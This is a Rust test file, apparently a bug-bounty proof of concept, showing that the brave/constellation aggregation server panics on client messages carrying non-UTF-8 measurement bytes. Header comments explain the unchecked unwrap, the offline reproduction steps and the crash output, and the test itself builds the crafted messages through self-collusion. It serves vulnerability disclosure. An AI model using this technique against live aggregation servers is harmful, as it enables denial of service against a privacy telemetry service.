// Local, offline PoC against the real brave/constellation source tree
// (commit 5812bad6a7dd871f8f83d3bfb29bb477831a3d85, matching the raw
// data under scripts/bugbounty/out/brave_constellation/raw/).
//
// Demonstrates that a client-controlled, non-UTF8 measurement value
// causes the aggregation server (`api::server::aggregate`) to panic
// via an unchecked `String::from_utf8(...).unwrap()` in
// `src/format.rs` (`impl From<PartialRecoveredMessage> for
// OutputMeasurement`).
//
// No live Brave infrastructure is contacted. This only exercises the
// library's own client/server code paths in-process, using the
// STARLite local-randomness-sampling API so no external randomness
// server is required.
//
// How this was run (offline, sandboxed):
//   git clone https://github.com/brave/constellation.git
//   git -C constellation checkout 5812bad6a7dd871f8f83d3bfb29bb477831a3d85
//   cp poc_nonutf8_panic.rs constellation/tests/
//   cd constellation && cargo test --test poc_nonutf8_panic -- --nocapture
//
// Observed result (abridged):
//   thread '...' panicked at src/format.rs:134:58:
//   called `Result::unwrap()` on an `Err` value: FromUtf8Error { bytes: [255, 254, 0, 1], ... }
//   stack backtrace:
//     ...
//     4: <star_constellation::format::OutputMeasurement as core::convert::From<...>>::from
//              at ./src/format.rs:134:58
//     5: star_constellation::api::server::aggregate
//              at ./src/api.rs:194:22
//   test non_utf8_measurement_panics_aggregation_server - should panic ... ok

use star_constellation::api::{client, server};

#[test]
#[should_panic(expected = "Result::unwrap()` on an `Err` value")]
fn non_utf8_measurement_panics_aggregation_server() {
    let epoch = 0u8;
    let threshold = 3u32;

    // Attacker-controlled measurement: a single layer whose bytes are
    // NOT valid UTF-8 (0xFF, 0xFE are invalid UTF-8 leading bytes).
    let malicious_measurement: Vec<Vec<u8>> = vec![vec![0xFF, 0xFE, 0x00, 0x01]];

    let aux = b"x".to_vec();

    // The attacker just needs to submit `threshold` copies of their
    // own message (self-collusion); no cooperation from real users
    // or the randomness server is required because this reaches the
    // threshold on the attacker's own submissions.
    let messages: Vec<Vec<u8>> = (0..threshold)
        .map(|_| {
            client::construct_message_with_local_sampling(
                &malicious_measurement,
                epoch,
                threshold,
                &aux,
            )
            .expect("client message construction should succeed")
        })
        .collect();

    // This call represents the aggregation server processing
    // submitted client messages. It panics instead of returning an
    // Err(...), crashing (or at minimum poisoning/aborting) whatever
    // thread/process invoked it, with no way for the caller to
    // recover via normal Rust error handling.
    let _ = server::aggregate(&messages, threshold, epoch, malicious_measurement.len());
}
